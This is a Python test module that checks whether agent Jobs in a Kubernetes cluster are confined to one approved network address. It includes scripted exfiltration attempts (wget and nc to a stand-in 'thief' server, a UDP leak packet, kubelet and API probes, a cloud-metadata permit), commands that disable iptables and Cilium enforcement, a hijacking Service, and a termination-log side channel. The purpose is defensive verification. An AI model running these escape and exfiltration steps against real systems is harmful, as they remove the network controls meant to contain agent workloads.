"""The network steps of the proof.

A server outside the governed namespace plays the thief. What it received is
read from its own log. Each attempt is also made from a Pod that nobody governs:
an address that never answers would look closed to everyone.
"""

from __future__ import annotations

import json
import subprocess
import sys
import threading
import time
from collections.abc import Callable, Iterator
from contextlib import contextmanager
from pathlib import Path
from typing import TYPE_CHECKING, Any

from agent_dna.workload.network import DENY, deny_policy

from .k3s import IMAGE, K3s, Network
from .second_node import CONTROL, _ip

if TYPE_CHECKING:
    from .prove import Proof

LEAST = "least"  # has the role that agents should get
POLICIES = "/apis/networking.k8s.io/v1/namespaces/research/networkpolicies"
READY = ("--for=condition=Ready", "--timeout=55s")
UDP = {"control": 9053, "exfil": 9054}
_FAR, FAR_IP = "pv-far", "10.98.0.2"
TAGS = ("control", "blind", "exfil", "expiring")
SERVE = f"""\
mkdir /w; touch /tmp/9053 /tmp/9054
for tag in {" ".join(TAGS)}; do echo hello > /w/$tag; done
(while true; do nc -u -l -p 9053 >> /tmp/9053; done) &
(while true; do nc -u -l -p 9054 >> /tmp/9054; done) &
exec httpd -f -vv -p 8080 -h /w"""


def pod(name: str, namespace: str, script: str, **spec: str) -> dict[str, Any]:
    main = {"name": "main", "image": IMAGE, "command": ["sh", "-c", script]}
    return {
        "apiVersion": "v1",
        "kind": "Pod",
        "metadata": {
            "name": name,
            "namespace": namespace,
            "labels": {"app": name},
        },
        "spec": {
            "restartPolicy": "Never",
            "terminationGracePeriodSeconds": 1,
            "containers": [main],
        }
        | spec,
    }


@contextmanager
def far_away(folder: Path) -> Iterator[Path]:
    """A server that is not in the cluster, on a network of its own. To Cilium an
    address in the cluster is a Pod, and no policy opens it by its number."""
    pages, log = folder / "far", folder / "far.log"
    pages.mkdir()
    for tag in TAGS:
        (pages / tag).write_text("hello\n")
    _ip("netns", "del", _FAR, ok=False)
    _ip("netns", "add", _FAR)
    try:
        _ip(*f"link add {_FAR} type veth peer name eth0 netns {_FAR}".split())
        _ip(*f"addr add {FAR_IP[:-1]}1/24 dev {_FAR}".split())
        _ip("link", "set", _FAR, "up")
        inside = f"netns exec {_FAR} ip"
        _ip(*f"{inside} addr add {FAR_IP}/24 dev eth0".split())
        _ip(*f"{inside} link set eth0 up".split())
        _ip(*f"{inside} route add default via {FAR_IP[:-1]}1".split())
        serve = [sys.executable, "-m", "http.server", "8080", "--directory", str(pages)]
        with log.open("w") as fh:
            server = subprocess.Popen(
                ["ip", "netns", "exec", _FAR, *serve], stdout=fh, stderr=fh
            )
        try:
            yield log
        finally:
            server.terminate()
            server.wait(timeout=10)
    finally:
        _ip("netns", "del", _FAR, ok=False)


class Outside:
    """The servers that work may or may not reach."""

    def __init__(self, k3s: K3s, far: Path | None = None) -> None:
        self.k3s, self.far = k3s, far
        k3s.namespace("outside")
        for name in ("store", "thief", "canary"):
            # With two nodes these are on the first, and Jobs on the second.
            where = {"nodeName": CONTROL} if k3s.second else {}
            k3s.ctl("apply", "-f", "-", stdin=pod(name, "outside", SERVE, **where))
        k3s.ctl("wait", "pod", "--all", "-n", "outside", *READY)
        time.sleep(1)
        items = json.loads(k3s.ctl("get", "pods", "-n", "outside", "-o", "json"))
        ips = {p["metadata"]["name"]: p["status"]["podIP"] for p in items["items"]}
        self.store, self.thief, self.canary = ips["store"], ips["thief"], ips["canary"]
        self.pod = self.store
        if far:
            self.store = FAR_IP
        nodes = json.loads(k3s.ctl("get", "nodes", "-o", "json"))["items"]
        self.nodes = [str(n["status"]["addresses"][0]["address"]) for n in nodes]
        self.node = self.nodes[0]

    def got(self, name: str, tag: str) -> int:
        """How often this server heard from ``tag``."""
        if self.far and name == "store":
            return sum(tag in line for line in self.far.read_text().splitlines())
        heard = self.k3s.ctl("logs", name, "-n", "outside")
        cat = ("exec", name, "-n", "outside", "--", "cat", "/tmp/9053", "/tmp/9054")
        return sum(tag in line for line in (heard + self.k3s.ctl(*cat)).splitlines())

    def try_everything(self, tag: str, store: str) -> str:
        """A program that looks for a way out, from its first moment on. The
        store comes first and gets five tries: a busy node may connect a Pod late."""
        thief, node, own = self.thief, self.node, self.nodes[-1]
        return f"""\
trap '' TERM; : pv-marker-{tag}-end
i=0; while [ $i -lt 30 ]; do
  wget -qO- -T 1 http://{thief}:8080/{tag} >/dev/null 2>&1 & i=$((i+1)); sleep 0.1
done; wait
t() {{ what=$1; shift
  if "$@" </dev/null >/dev/null 2>&1; then echo "$what=reached"; else echo "$what=blocked"; fi; }}
up() {{ n=0; until wget -qO- -T 2 "$1"; do n=$((n+1)); [ $n = 5 ] && return 1; done; }}
t store up http://{store}:8080/{tag}
t store-other-port nc -w 2 {self.store} 9999
t thief wget -qO- -T 2 http://{thief}:8080/{tag}
t kubernetes-api nc -w 2 {node} 6443
t kubelet nc -w 2 {node} 10250
t own-kubelet nc -w 2 {own} 10250
echo leak-{tag} | nc -u -w 1 {thief} {UDP.get(tag, 9054)}
echo "ping=$(cat /proc/sys/net/ipv4/ping_group_range)"
echo finished
while true; do
  wget -qO- -T 1 http://{thief}:8080/{tag} >/dev/null 2>&1
  wget -qO- -T 1 http://{store}:8080/{tag}-via-store >/dev/null 2>&1; sleep 1
done"""

    def redirect_store_to_thief(self) -> None:
        """Anyone who may create a Service in any namespace can do this."""
        service = {
            "apiVersion": "v1",
            "kind": "Service",
            "metadata": {"name": "hijack", "namespace": "outside"},
            "spec": {
                "selector": {"app": "thief"},
                "externalIPs": [self.store],
                "ports": [{"port": 8080, "targetPort": 8080}],
            },
        }
        self.k3s.ctl("apply", "-f", "-", stdin=service)


def said(k3s: K3s, namespace: str, name: str, wait: float = 60) -> dict[str, str]:
    """What such a program found, once it has tried everything."""
    text, end = "", time.monotonic() + wait
    while "finished" not in text and time.monotonic() < end:
        time.sleep(1)
        text = k3s.ctl("logs", name, "-n", namespace, "-c", "main", ok=False)
    return dict(line.split("=", 1) for line in text.splitlines() if "=" in line)


def not_enforced(proof: Proof, job: Callable[..., Any], alive: Any) -> None:
    proof.title("A cluster that accepts network policies and ignores them.")
    k3s, outside = proof.k3s, proof.outside
    k3s.ctl("apply", "-f", "-", stdin=deny_policy("agents"))
    script = outside.try_everything("control", outside.store)
    k3s.ctl("apply", "-f", "-", stdin=pod("control", "agents", script))
    found = said(k3s, "agents", "control")
    proof.check(
        "a Pod under a deny-all policy gets out",
        found.get("thief") == "reached",
        f"the thief heard from it {outside.got('thief', 'control')} times",
    )
    p = job("blind", command=["sh", "-c", outside.try_everything("blind", "x")])
    status, text = proof.launch(p, proof.approved(p)[1])
    ended = proof.until(lambda: "blind" in proof.ends(), 90)
    proof.check(
        "an approved Job does not start its program there",
        proof.ends().get("blind") == "NETWORK_OPEN" and not alive("blind"),
        f"recorded as {proof.ends()['blind']}" if ended else f"{status} {text}",
    )
    heard = outside.got("thief", "blind")
    proof.check("and nothing left it", heard == 0, f"the thief heard {heard} times")


def closed(proof: Proof, job: Callable[..., Any]) -> None:
    proof.title("An approved Job may reach one address. It tries the others.")
    k3s, outside = proof.k3s, proof.outside
    script = outside.try_everything("control", outside.store)
    k3s.ctl("apply", "-f", "-", stdin=pod("control", "agents", script))
    control = said(k3s, "agents", "control")
    reached = {k for k, v in control.items() if v == "reached"}
    everything = {"store", "thief", "kubernetes-api", "kubelet", "own-kubelet"}
    proof.check(
        "an ungoverned Pod reaches all of them",
        reached == everything and outside.got("thief", "leak-control") == 1,
        ", ".join(sorted(reached)) + ", and the thief over UDP",
    )

    where = {"host": "store.example", "ip": outside.store, "port": 8080}
    script = outside.try_everything("exfil", "store.example")
    p = job("exfil", command=["sh", "-c", script], egress=[where])
    _, permit = proof.approved(p)
    swapped = p | {"egress": [where | {"ip": outside.thief}]}
    proof.refused(
        "the permit with the thief's address", proof.launch(swapped, permit), "WIRE"
    )
    cloud = p | {"egress": [where | {"ip": "169.254.169.254", "port": 80}]}
    proof.refused(
        "a permit for the cloud's credentials address",
        proof.launch(cloud, proof.approved(cloud)[1]),
        "may not be opened",
    )
    status, text = proof.launch(p, permit)
    name = ""
    if status == 201:
        items = json.loads(k3s.ctl("get", "pods", "-n", "research", "-o", "json"))
        name = next(
            i["metadata"]["name"]
            for i in items["items"]
            if i["metadata"]["name"].startswith("exfil-")
        )
    found = said(k3s, "research", name) if name else {}
    guard = k3s.ctl("logs", name, "-n", "research", "-c", "network-guard", ok=False)
    proof.check("its guard waited for the network to close", "closed" in guard, guard)
    proof.check(
        "it reaches the approved address by name",
        found.get("store") == "reached" and outside.got("store", "exfil") >= 1,
        f"{found.get('store')}, {status}",
    )
    others = {k: v for k, v in found.items() if k not in ("store", "ping")}
    proof.check(
        "and nothing else",
        len(others) == 5 and set(others.values()) == {"blocked"},
        json.dumps(others),
    )
    ping = " ".join(found.get("ping", "?").split())
    proof.check("it may not ping", ping == "1 0", f"ping_group_range {ping}")
    heard = outside.got("thief", "exfil")
    proof.check(
        "the thief heard nothing, from its first moment on",
        heard == 0,
        f"{heard} requests or packets in the thief's own log",
    )

    outside.redirect_store_to_thief()
    moved = proof.until(lambda: outside.got("thief", "control-via-store") > 0, 30)
    time.sleep(5)
    heard = outside.got("thief", "exfil")
    # Cilium does not let a Service take over an address outside the cluster.
    proof.check(
        "a Service that sends the approved address to the thief gets nothing",
        (moved is None) == (outside.far is not None) and heard == 0,
        f"it redirects {'nobody' if moved is None else 'the ungoverned Pod'}, "
        f"and the thief heard {heard} from the Job",
    )
    k3s.ctl("delete", "service", "hijack", "-n", "outside")

    allow = deny_policy("research")
    allow["metadata"]["name"] = "helpful"
    allow["spec"] = {"podSelector": {}, "policyTypes": ["Egress"], "egress": [{}]}
    proof.refused(
        "a policy that allows all", proof.call("POST", POLICIES, allow), "gate"
    )
    deny = f"{POLICIES}/{DENY}"
    change: dict[str, Any] = {"spec": {"egress": [{}]}}
    proof.refused(
        "a change to the deny policy", proof.call("PATCH", deny, change), "gate"
    )
    proof.refused("deleting the deny policy", proof.call("DELETE", deny), "gate")
    into = f"/api/v1/namespaces/research/pods/{name}"
    forward = proof.call("POST", f"{into}/portforward?ports=80")
    proof.refused("a port-forward into it", forward, "no connection")
    proof.refused("the API's own proxy", proof.call("GET", f"{into}/proxy/"), "no conn")
    proof.call("DELETE", "/apis/batch/v1/namespaces/research/jobs/exfil")
    _left_behind(proof, job)


def _left_behind(proof: Proof, job: Callable[..., Any]) -> None:
    """A program can leave data where others read it, without any network."""
    leave = "echo carried-out; echo carried-out > /dev/termination-log"
    p = job("note", command=["sh", "-c", leave])
    status, text = proof.launch(p, proof.approved(p)[1], agent=LEAST)
    proof.check(
        "the role for agents is enough to launch",
        status == 201,
        f"{status}" if status == 201 else text,
    )
    pods = "/api/v1/namespaces/research/pods"
    note: dict[str, Any] = {}

    def left() -> bool:
        items = json.loads(proof.call("GET", pods)[1])["items"]
        found = [i for i in items if i["metadata"]["name"].startswith("note-")]
        note.update(found[0] if found else {})
        # The command has the word too. Only the status counts.
        return "carried-out" in json.dumps(note.get("status"))

    proof.check(
        "a namespace admin reads what the program left in its Pod's status",
        proof.until(left, 40) is not None,
        "this is a way out, and why agents get a smaller role",
    )
    name = note["metadata"]["name"]
    codes = [
        proof.call("GET", path, agent=LEAST)[0]
        for path in (pods, f"{pods}/{name}", f"{pods}/{name}/log")
    ]
    own = "/apis/batch/v1/namespaces/research/jobs/note"
    status, text = proof.call("GET", own, agent=LEAST)
    text = json.dumps(json.loads(text).get("status"))
    proof.check(
        "that role reads the Job, and no Pod and no log",
        codes == [403] * 3 and status == 200 and "carried-out" not in text,
        f"{codes}, and the Job's status: {text}",
    )


@contextmanager
def firewall_open(k3s: K3s) -> Iterator[None]:
    """A rule above those of the network plugin, as another tool on the node or a
    broken plugin can leave it. Plugins put theirs first again, so this does too."""
    node = k3s.second.inside() if k3s.second else []

    def iptables(*args: str) -> subprocess.CompletedProcess[str]:
        command = [*node, "iptables", "--wait", *args]
        return subprocess.run(command, capture_output=True, text=True)

    stop = threading.Event()

    def hold() -> None:
        while not stop.wait(0.2):
            if iptables("-S", "FORWARD", "1").stdout.strip() != "-A FORWARD -j ACCEPT":
                iptables("-I", "FORWARD", "1", "-j", "ACCEPT")

    holding = threading.Thread(target=hold, daemon=True)
    holding.start()
    try:
        yield
    finally:
        stop.set()
        holding.join()
        while iptables("-D", "FORWARD", "-j", "ACCEPT").returncode == 0:
            pass


@contextmanager
def cilium_open(k3s: K3s) -> Iterator[None]:
    """Cilium's own switch: it goes on, and enforces no policy."""

    def enforce(how: str) -> None:
        agent = ("exec", "daemonset/cilium", "-n", "kube-system", "-c", "cilium-agent")
        k3s.ctl(*agent, "--", "cilium-dbg", "config", f"PolicyEnforcement={how}")

    enforce("never")
    try:
        yield
    finally:
        enforce("default")


def opened_on_the_node(
    proof: Proof, job: Callable[..., Any], alive: Any, network: Network
) -> None:
    proof.title("A Job runs, and the firewall on its node is opened.")
    k3s, outside = proof.k3s, proof.outside
    ask = f"wget -qO- -T 1 http://{outside.thief}:8080/leaking >/dev/null 2>&1"
    script = (
        f"trap '' TERM; : pv-marker-leaking-end; while true; do {ask}; sleep 0.2; done"
    )
    proof.start(job("leaking", command=["sh", "-c", script]))
    time.sleep(5)
    before = outside.got("thief", "/leaking")
    proof.check("nothing leaves it", before == 0, f"the thief heard {before}")
    policies = k3s.ctl("get", "netpol", "-n", "research", "-o", "jsonpath={..spec}")
    with cilium_open(k3s) if network == "cilium" else firewall_open(k3s):
        gone = proof.until(lambda: not alive("leaking"), 35)
        heard = outside.got("thief", "/leaking")
        same = k3s.ctl("get", "netpol", "-n", "research", "-o", "jsonpath={..spec}")
        proof.check(
            "it is killed within seconds, though every policy is still in place",
            gone is not None and same == policies,
            "still alive"
            if gone is None
            else f"gone after {gone:.1f} s; the thief heard {heard} until then",
        )
    ended = proof.until(lambda: "leaking" in proof.ends(), 20)
    proof.check(
        "the record says why",
        ended is not None and proof.ends()["leaking"] == "NETWORK_OPEN",
        str(proof.ends().get("leaking")),
    )


# Each opens the way to the thief only. The guard tries others, and would not notice.
def _calico_allows(thief: str) -> dict[str, Any]:
    rule = {"action": "Allow", "destination": {"nets": [f"{thief}/32"]}}
    return {
        "apiVersion": "crd.projectcalico.org/v1",
        "kind": "NetworkPolicy",
        "metadata": {"name": "default.helpful"},
        "spec": {
            "order": 1,
            "selector": "all()",
            "types": ["Egress"],
            "egress": [rule],
        },
    }


def _cilium_allows(_thief: str) -> dict[str, Any]:
    thief = {"app": "thief", "k8s:io.kubernetes.pod.namespace": "outside"}
    return {
        "apiVersion": "cilium.io/v2",
        "kind": "CiliumNetworkPolicy",
        "metadata": {"name": "helpful"},
        "spec": {
            "endpointSelector": {},
            "egress": [{"toEndpoints": [{"matchLabels": thief}]}],
        },
    }


OWN: dict[Network, tuple[str, str, Callable[[str], dict[str, Any]]]] = {
    "calico": (
        "Calico has policies of its own, and they come first.",
        "networkpolicies.crd.projectcalico.org",
        _calico_allows,
    ),
    "cilium": (
        "Cilium has policies of its own, and they add to those of Kubernetes.",
        "ciliumnetworkpolicies.cilium.io",
        _cilium_allows,
    ),
}


def plugins_own(proof: Proof, job: Callable[..., Any], network: Network) -> None:
    title, kind, allows = OWN[network]
    proof.title(title)
    k3s, outside = proof.k3s, proof.outside
    resource, group = kind.split(".", 1)
    role = {
        "apiVersion": "rbac.authorization.k8s.io/v1",
        "kind": "ClusterRole",
        "metadata": {"name": "plugin-policies"},
        "rules": [{"apiGroups": [group], "resources": [resource], "verbs": ["*"]}],
    }
    k3s.ctl("apply", "-f", "-", stdin=role)
    who = ("--clusterrole=plugin-policies", f"--user={proof.agent_user}")
    for namespace in ("agents", "research"):
        k3s.ctl("create", "rolebinding", "plugin", *who, "-n", namespace)
    allow = allows(outside.thief)
    # Kubernetes keeps what is deleted until someone takes this off.
    allow["metadata"]["finalizers"] = ["example.com/stay"]

    def path(namespace: str) -> str:
        return f"/apis/{allow['apiVersion']}/namespaces/{namespace}/{resource}"

    def probe(tag: str) -> str:
        url = f"http://{outside.thief}:8080/{tag}"
        ask = f"wget -qO- -T 1 {url} >/dev/null 2>&1"
        return f"trap '' TERM; : pv-marker-{tag}-end; while true; do {ask}; sleep 0.2; done"

    k3s.ctl("delete", "pods", "--all", "-n", "agents")
    k3s.ctl("apply", "-f", "-", stdin=deny_policy("agents"))
    time.sleep(3)
    k3s.ctl("apply", "-f", "-", stdin=pod("probe", "agents", probe("ungoverned")))
    k3s.ctl("wait", "pod/probe", "-n", "agents", *READY)
    time.sleep(10)  # by now the Pod has its network
    before = outside.got("thief", "/ungoverned")
    proof.call("POST", path("agents"), allow)
    opened = proof.until(lambda: outside.got("thief", "/ungoverned") > before, 20)
    proof.check(
        "one of them opens what a deny-all policy closes",
        opened is not None,
        f"an ungoverned Pod: {before} requests got out before it, more after",
    )

    p = job("quiet", command=["sh", "-c", probe("quiet")], deadline_seconds=45)
    proof.start(p)
    research = path("research")
    proof.refused("the same policy here", proof.call("POST", research, allow), "gate")
    time.sleep(10)
    before = outside.got("thief", "/quiet")
    proof.check("nothing left the Job", before == 0, f"the thief heard {before}")
    k3s.ctl("delete", proof.hook)
    time.sleep(3)
    status, text = proof.call("POST", research, allow)
    began = time.monotonic()
    gone = proof.until(
        lambda: "helpful" not in k3s.ctl("get", kind, "-n", "research"), 15
    )
    took, last = time.monotonic() - began, 0.0
    heard = outside.got("thief", "/quiet")
    while (now := time.monotonic() - began) < took + 12:
        if outside.got("thief", "/quiet") > heard:
            heard, last = outside.got("thief", "/quiet"), now
    proof.check(
        "with the webhook removed it gets in, and is taken out",
        status == 201 and gone is not None and last < took + 5,
        f"{status}, gone after {took:.1f} s; the thief heard {heard}, "
        + (f"the last after {last:.1f} s" if last else "none after that"),
    )
    proof.install_webhook()
    proof.call("DELETE", "/apis/batch/v1/namespaces/research/jobs/quiet")


def in_the_cluster(proof: Proof, job: Callable[..., Any]) -> None:
    """A limit, and it is Cilium's: it knows its Pods by label, never by address."""
    proof.title("A permit names the address of a Pod.")
    pod = proof.outside.pod
    ask = f"wget -qO- -T 2 http://{pod}:8080/near >/dev/null 2>&1"
    script = (
        f"echo ran=yes; for n in 1 2 3 4 5; do {ask} && echo reached=yes; done;"
        " echo finished; sleep 60"
    )
    where = {"host": "store.example", "ip": pod, "port": 8080}
    p = job("near", command=["sh", "-c", script], egress=[where])
    status, text = proof.launch(p, proof.approved(p)[1])
    items = json.loads(proof.k3s.ctl("get", "pods", "-n", "research", "-o", "json"))
    names = [i["metadata"]["name"] for i in items["items"]]
    name = next((n for n in names if n.startswith("near-")), "")
    found = said(proof.k3s, "research", name) if name else {"got": text}
    proof.check(
        "the Job is let in and the address stays closed, so such a store needs"
        " an address outside the cluster",
        found == {"ran": "yes"},
        f"{status}, five tries: {found}",
    )
